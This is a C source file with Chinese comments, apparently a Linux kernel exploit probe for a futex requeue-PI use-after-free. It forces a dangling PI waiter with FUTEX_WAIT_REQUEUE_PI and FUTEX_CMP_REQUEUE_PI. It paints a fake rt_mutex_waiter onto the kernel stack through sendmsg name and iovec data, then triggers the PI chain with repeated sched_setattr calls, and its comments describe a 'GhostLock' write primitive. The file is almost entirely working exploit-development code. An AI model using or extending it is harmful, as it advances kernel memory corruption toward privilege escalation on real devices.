/* ghost_chain_probe2.c —— 修正版的"链入口"探针
 *
 * 与 probe1 的差别（probe1 没崩，原因已定位）：
 *   1) __sched_setscheduler() 在「policy 不变 && nice 不变」时会直接 return 0，
 *      根本到不了 `if (pi) rt_mutex_adjust_pi(p)`。所以必须【交替】nice，
 *      让每次调用都真的走一次 PI 链。
 *   2) 不再在 waiter 还活着时打 sched_setattr（那会把真实 waiter 重新 enqueue，
 *      破坏后续回滚状态）。只在 sendmsg 画完栈之后才开始打。
 *   3) waiter 画完栈后纯用户态自旋，不再 sleep（避免 syscall 覆盖栈）。
 *
 * 判读：
 *   设备 panic/重启    => 悬空 pi_blocked_on 指向我们画的伪 waiter，链走到 [5]
 *                         raw_spin_trylock(BAD_LOCK) 崩 => UAF + 载体 + 入口全成立
 *   一直 ret=0 不崩    => pi_blocked_on 为空或链在 [2]~[5] 之前退出
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <signal.h>

#include <linux/futex.h>

#define BAD_LOCK 0xdead000000000000ULL

static uint32_t f_wait, f_pi_target, f_pi_chain;
static atomic_int waiter_ready, owner_started, waiter_entered, owner_blocked;
static atomic_int waiter_tid, owner_tid, trigger_go, painted, stop_spin, call_done, call_ret;
static atomic_int g_self_prio;

static pthread_t g_waiter;

static void sig_noop(int sig) { (void)sig; }

static long futex_op(uint32_t *uaddr, int op, uint32_t val,
                     const struct timespec *to, uint32_t *uaddr2, uint32_t val3) {
  return syscall(SYS_futex, uaddr, op, val, to, uaddr2, val3);
}

static int wait_state(int tid, char want, int timeout_ms) {
  char path[64], buf[256];
  if (tid <= 0) return 0;
  snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
  for (int i = 0; i < timeout_ms; i++) {
    FILE *f = fopen(path, "r");
    if (f) { if (fgets(buf, sizeof(buf) - 1, f)) {} fclose(f); }
    char *rp = strchr(buf, ')');
    if (rp && rp[1] == ' ' && rp[2] == want) return 1;
    usleep(1000);
  }
  return 0;
}

static int make_blocked_pair(int fds[2]) {
  int sv[2];
  if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) return -1;
  int sndbuf = 4096;
  setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
  struct timeval tv = { .tv_sec = 0, .tv_usec = 300000 };
  setsockopt(sv[0], SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
  int flags = fcntl(sv[0], F_GETFL, 0);
  fcntl(sv[0], F_SETFL, flags | O_NONBLOCK);
  static unsigned char fill[0x20000];
  memset(fill, 0x41, sizeof(fill));
  while (send(sv[0], fill, sizeof(fill), MSG_NOSIGNAL) > 0) { }
  fcntl(sv[0], F_SETFL, flags);
  fds[0] = sv[0]; fds[1] = sv[1];
  return 0;
}

static int sched_setattr_pol(int tid, int policy, int nice);

static int sched_setattr_nice(int tid, int nice) {
  struct {
    uint32_t size, sched_policy;
    uint64_t sched_flags;
    int32_t sched_nice;
    uint32_t sched_priority;
    uint64_t sched_runtime, sched_deadline, sched_period;
  } attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = SCHED_NORMAL;
  attr.sched_nice = nice;
  return (int)syscall(SYS_sched_setattr, tid, &attr, 0);
}

static int sched_setattr_pol(int tid, int policy, int nice) {
  struct {
    uint32_t size, sched_policy;
    uint64_t sched_flags;
    int32_t sched_nice;
    uint32_t sched_priority;
    uint64_t sched_runtime, sched_deadline, sched_period;
  } attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = (uint32_t)policy;
  attr.sched_nice = nice;
  return (int)syscall(SYS_sched_setattr, tid, &attr, 0);
}

/* 在 waiter 自己的 do_futex 帧 T-0x190 处画伪 rt_mutex_waiter */
static int mh_msg_namelen_wide;
static void carrier_sendmsg(void) {
  if (getenv("NO_CARRIER")) { fprintf(stderr, "[probe] carrier SKIPPED (control run)\n"); return; }
  int fds[2];
  if (make_blocked_pair(fds) != 0) return;

  static unsigned char payload[0x10000];
  memset(payload, 0x42, sizeof(payload));

  unsigned char name[128];
  memset(name, 0, sizeof(name));
  uint64_t task = 0xffffff8008080000ULL;
  { const char *tv=getenv("TASK_ADDR"); if(tv) task=strtoull(tv,NULL,0); }
  uint64_t lock = BAD_LOCK - 8;
  const char *hang = getenv("LEAK_OBJ");
  if (hang && *hang) lock = strtoull(hang, NULL, 0);   /* HANG 判定：mapped + u32!=0 */
  uint64_t prio = getenv("SAFE_PRIO") ? 139ULL : ((getenv("POLCNG")||getenv("PRIO120")) ? 120ULL : 0ULL);
  if (getenv("SELFPRIO")) prio = (uint64_t)(unsigned)atomic_load(&g_self_prio);  /* SAFE_PRIO: 与 nice=19 的 prio 相等 */
  uint64_t dl = 0;
  /* name 基址 = T-0x168；waiter = T-0x190
   *   waiter->task     = T-0x160 = name[0x08]
   *   waiter->lock     = T-0x158 = name[0x10]
   *   waiter->prio+pad = T-0x150 = name[0x18]
   *   waiter->deadline = T-0x148 = name[0x20]  */
  int sh = getenv("SHIFT") ? -8 : 0;
  { const char *po=getenv("PRIO_OFF"); if(po) sh = (int)strtol(po,NULL,0) - 0x18; }  /* PRIO_OFF 直接指定 name 字节偏移 */
  if (getenv("ONLY_PRIO")) {
    /* 外科手术式：只写 prio 一个 qword，保留 tree_entry/pi_tree_entry/
     * task/lock 的原始残留值，避免 rb_erase_cached 踩到被我们改坏的 rb_node */
    memcpy(name + 0x18 + sh, &prio, 8);
  } else {
    memcpy(name + 0x08 + sh, &task, 8);
    memcpy(name + 0x10 + sh, &lock, 8);
    memcpy(name + 0x18 + sh, &prio, 8);
    memcpy(name + 0x20 + sh, &dl, 8);
  }

  struct iovec iov[8];
  memset(iov, 0, sizeof(iov));
  if (getenv("WIDE139")) {
    /* 把 qword 139 铺满 name（prio 是 qword 的低 32 位，任何 8 字节对齐的
     * prio 槽落在这里都会读到 139）*/
    for (int i = 0; i + 8 <= (int)sizeof(name); i += 8) { name[i] = 0x8b; }
  }
  if (getenv("IOV139")) {
    /* 只铺 iovstack 段 [T-0x1e8, T-0x169]：8 个 iovec 全部写成 32 位 139 模式
     * ⇒ 该区间内任意 4 字节对齐位置读到的 int 都是 139。name 不动（namelen=0）*/
    const uint64_t pat = 0x0000008B0000008BULL;
    for (int i = 0; i < 8; i++) { iov[i].iov_base = (void *)(uintptr_t)pat; iov[i].iov_len = pat; }
    mh_msg_namelen_wide = 2;   /* 2 = 不拷 name */
  }
  if (getenv("WIDE139W")) {
    /* 整窗铺 32 位 139：qword = 0x0000008B0000008B
     * ⇒ 无论 waiter->prio 落在窗口内哪个 4 字节对齐位置，读到的 int 都是 139
     * 配合 sched_setattr(nice=19)：__setscheduler 先把 p->prio 改成 139，
     * 随后 rt_mutex_adjust_pi(p) 的 rt_mutex_waiter_equal() 相等 ⇒ 干净返回 */
    const uint64_t pat = 0x0000008B0000008BULL;
    for (int i = 0; i + 8 <= (int)sizeof(name); i += 8) memcpy(name + i, &pat, 8);
    for (int i = 0; i < 8; i++) { iov[i].iov_base = (void *)(uintptr_t)pat; iov[i].iov_len = pat; }
    mh_msg_namelen_wide = 1;
  }
  if (getenv("FILL13B")) {
    /* 把整窗（name 128B + iovstack 128B）填成 0x8b=139：
     * rt_mutex_adjust_pi 只读 waiter->prio，命中任意偏移都会 early-return */
    memset(name, 0x8b, sizeof(name));
    for (int i = 0; i < 8; i++) { iov[i].iov_base = (void *)139; iov[i].iov_len = 139; }
    if (sh) { }   /* 偏移无关 */
  } else {
    iov[0].iov_base = payload;
    iov[0].iov_len = sizeof(payload);
  }

  struct msghdr mh;
  memset(&mh, 0, sizeof(mh));
  mh.msg_name = name;
  mh.msg_namelen = (mh_msg_namelen_wide == 2) ? 0 : (mh_msg_namelen_wide ? 128 : 40);
  mh.msg_iov = iov;
  mh.msg_iovlen = 8;

  fprintf(stderr, "[probe] paint: task=%#llx lock=%#llx prio=%llu\n",
          (unsigned long long)task, (unsigned long long)lock, (unsigned long long)prio);
  errno = 0;
  int r;
  if (getenv("SENDMMSG")) {
    struct mmsghdr mm[1];
    memset(mm, 0, sizeof(mm));
    mm[0].msg_hdr = mh;
    r = (int)syscall(SYS_sendmmsg, fds[0], mm, 1, MSG_NOSIGNAL);
  } else {
    r = (int)sendmsg(fds[0], &mh, MSG_NOSIGNAL);
  }
  fprintf(stderr, "[probe] sendmsg ret=%d errno=%d  (fds 保持打开，避免后续 syscall 覆盖 T-0x190)\n", r, errno);
  /* 关键：不要在触发窗口内 close/其它 syscall，它们会用同一段内核栈 */
}

static void *waiter_thread(void *arg) {
  (void)arg;
  atomic_store(&waiter_tid, (int)syscall(SYS_gettid));
  futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_started)) usleep(500);

  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  ts.tv_nsec += 400000000; if (ts.tv_nsec >= 1000000000) { ts.tv_nsec -= 1000000000; ts.tv_sec += 1; }
  atomic_store(&waiter_entered, 1);
  errno = 0;
  long w = futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &ts, &f_pi_target, 0);
  fprintf(stderr, "[probe] waiter WAIT_REQUEUE_PI ret=%ld errno=%d -> reclaim\n", w, errno);

  if (!getenv("NOSTAT")) {
    char pth[64], b2[512]; snprintf(pth,sizeof(pth),"/proc/self/task/%d/stat",(int)syscall(SYS_gettid));
    FILE *f2=fopen(pth,"r");
    if(f2){ if(fgets(b2,sizeof(b2),f2)){ char *rp=strchr(b2,')'); if(rp){ int st,pp,pg,se,tt,tg,fl,mf,cmf,maf,cmaf,ut,stm,cut,cst,prio,nice;
      if(sscanf(rp+2,"%c %d %d %d %d %d %d %d %d %d %d %d %d %d %d %d %d %d",&st,&pp,&pg,&se,&tt,&tg,&fl,&mf,&cmf,&maf,&cmaf,&ut,&stm,&cut,&cst,&prio,&nice)==17){
        fprintf(stderr,"[probe] SELF prio_field=%d nice=%d -> p->prio=%d\n",prio,nice,prio+100);
        atomic_store(&g_self_prio, prio+100);} } } fclose(f2);} }
  carrier_sendmsg();
  atomic_store(&painted, 1);
  if (getenv("UNLOCK_NOW")) {
    /* 立刻 unlock：不等 stop_spin，避免栈被别的 syscall 覆盖。
     * 这一路是 rt_mutex_slowunlock -> rt_mutex_dequeue -> rb_erase_cached，
     * 即 GhostLock 的原始写原语通道。 */
    errno = 0;
    long ur = futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    fprintf(stderr, "[probe] UNLOCK_NOW ret=%ld errno=%d\n", ur, errno);
    atomic_store(&call_done, 1);   /* 让 main 不用等 2s */
    atomic_store(&call_ret, (int)ur);
  }

  /* 纯用户态自旋，保证栈内容不被后续 syscall 覆盖 */
  while (!atomic_load(&stop_spin)) __asm__ volatile("yield" ::: "memory");
  futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  for (;;) pause();
  return NULL;
}

static void *owner_thread(void *arg) {
  (void)arg;
  atomic_store(&owner_tid, (int)syscall(SYS_gettid));
  futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  while (!atomic_load(&waiter_ready)) usleep(500);
  atomic_store(&owner_started, 1);
  atomic_store(&owner_blocked, 1);
  futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  for (;;) sleep(1);
  return NULL;
}

static void *consumer_thread(void *arg) {
  (void)arg;
  { /* 基线：触发之前对同一 tid 打一次 sched_setattr，验证 API 本身不卡 */
    int t0 = atomic_load(&waiter_tid);
    errno = 0;
    int r0 = sched_setattr_pol(t0, SCHED_NORMAL, 1);
    fprintf(stderr, "[probe] PRE sched_setattr(tid=%d nice=1) ret=%d errno=%d\n", t0, r0, errno);
  }
  while (!atomic_load(&painted)) __asm__ volatile("yield" ::: "memory");
  { int d = getenv("DELAY_MS") ? atoi(getenv("DELAY_MS")) : 300; if (d > 0) usleep(d * 1000); }
  if (getenv("NO_TRIGGER")) { fprintf(stderr, "[probe] trigger SKIPPED (control)\n"); for (;;) pause(); }
  int tid = atomic_load(&waiter_tid);
  /* 关键：交替 nice，保证每次调用都走到 if (pi) rt_mutex_adjust_pi(p) */
  int nices[2] = { 19, 0 };
  if (getenv("POLCNG") || getenv("SELFPRIO") || getenv("PRIO120")) { nices[0] = 0; nices[1] = 0; }   /* policy 切换时保持 nice=0 -> prio=120 */
  int limit = (getenv("SAFE_PRIO") || getenv("POLCNG") || getenv("PRIO120") || getenv("SELFPRIO")) ? 1 : 200000;
  for (int i = 0; i < limit; i++) {
    int pol = (getenv("POLCNG") || getenv("SELFPRIO")) ? SCHED_BATCH : SCHED_NORMAL;
    if (i < 6) {
      char pth[64], b2[512]; snprintf(pth,sizeof(pth),"/proc/self/task/%d/stat",tid);
      FILE *f2=fopen(pth,"r"); if(f2){ if(fgets(b2,sizeof(b2),f2)){ char *rp=strchr(b2,')'); if(rp) fprintf(stderr,"[probe] target stat(前):%s", rp+1);} fclose(f2);} 
      fprintf(stderr, "[probe] -> sched_setattr(tid=%d policy=%d nice=%d) #%d\n", tid, pol, nices[i & 1], i);
    }
    errno = 0;
    int r = sched_setattr_pol(tid, pol, nices[i & 1]);
    atomic_store(&call_ret, r); atomic_store(&call_done, 1);
    if (i < 6 || (i % 20000) == 0)
      fprintf(stderr, "[probe] sched_setattr(tid=%d nice=%d) #%d ret=%d errno=%d\n",
              tid, nices[i & 1], i, r, errno);
  }
  return NULL;
}

int main(void) {
  setvbuf(stderr, NULL, _IONBF, 0);
  pthread_t wt, ot, ct;
  struct sigaction sa; memset(&sa, 0, sizeof(sa)); sa.sa_handler = sig_noop; sa.sa_flags = 0;
  sigaction(SIGUSR1, &sa, NULL);
  pthread_create(&wt, NULL, waiter_thread, NULL);
  g_waiter = wt;
  pthread_create(&ot, NULL, owner_thread, NULL);
  pthread_create(&ct, NULL, consumer_thread, NULL);

  while (!atomic_load(&waiter_entered) || !atomic_load(&owner_blocked)) usleep(1000);
  int o = wait_state(atomic_load(&owner_tid), 'S', 5000);
  int w = wait_state(atomic_load(&waiter_tid), 'S', 5000);
  fprintf(stderr, "[probe] gate owner=%d waiter=%d\n", o, w);

  errno = 0;
  long r = futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (const struct timespec *)1,
                    &f_pi_target, 0);
  fprintf(stderr, "[probe] CMP_REQUEUE_PI ret=%ld errno=%d %s\n", r, errno,
          (r == -1 && errno == EDEADLK) ? "TRIGGER-OK" : "TRIGGER-BAD");

  /* ★ EDEADLK 之后立刻唤醒 waiter：走 handle_early_requeue_pi_wakeup() 的
   *   -EWOULDBLOCK 分支，不进入 rt_mutex_wait_proxy_lock/cleanup，
   *   避免 deref 已被 put_pi_state() 放掉的 pi_state。 */
  /* futex_wake() 对带 rt_waiter 的 waiter 直接返回 -EINVAL，不能用来唤醒；
   * 改用信号：futex_wait 可中断，handle_early 走 -ERESTARTNOINTR 分支，
   * 同样不进 rt_mutex_wait_proxy_lock/cleanup。sa_flags=0 避免 SA_RESTART 重入。 */
  /* 原代码这里只写了 (void)g_waiter; —— 信号从来没真正发出去。
   * 现在按设计发：EDEADLK 之后立刻用 SIGUSR1 唤醒 waiter，
   * 走 handle_early_requeue_pi_wakeup() 的 -ERESTARTNOINTR 分支。 */
  if (!getenv("NO_SIG")) {
    int wt = atomic_load(&waiter_tid);
    if (wt > 0) {
      int rr = (int)syscall(SYS_tgkill, getpid(), wt, SIGUSR1);
      fprintf(stderr, "[probe] tgkill(waiter=%d, SIGUSR1) ret=%d errno=%d\n", wt, rr, errno);
    }
  }

  for (int i = 0; i < 1500; i++) {          /* 等画像完成 */
    if (atomic_load(&painted)) break;
    usleep(1000);
  }
  int waited = 0;
  while (!atomic_load(&call_done) && waited < 2000) { usleep(1000); waited++; }
  fprintf(stderr, "[probe] VERDICT: painted=%d call_returned=%d ret=%d (waited %dms)\n",
          atomic_load(&painted), atomic_load(&call_done), atomic_load(&call_ret), waited);
  {
    char path[64], buf[512];
    snprintf(path, sizeof(path), "/proc/self/task/%d/stat", atomic_load(&waiter_tid));
    FILE *f = fopen(path, "r");
    if (f) {
      if (fgets(buf, sizeof(buf), f)) {
        char *rp = strchr(buf, ')');
        if (rp) fprintf(stderr, "[probe] waiter stat:%s", rp + 1);
      }
      fclose(f);
    }
  }
  usleep(800000);
  atomic_store(&stop_spin, 1);
  fprintf(stderr, "[probe] SURVIVED: chain not entered\n");
  if (getenv("HOLD")) for (;;) pause();   /* 保持悬空状态，不碰 mutex，便于外部判定 */
  _exit(0);
}
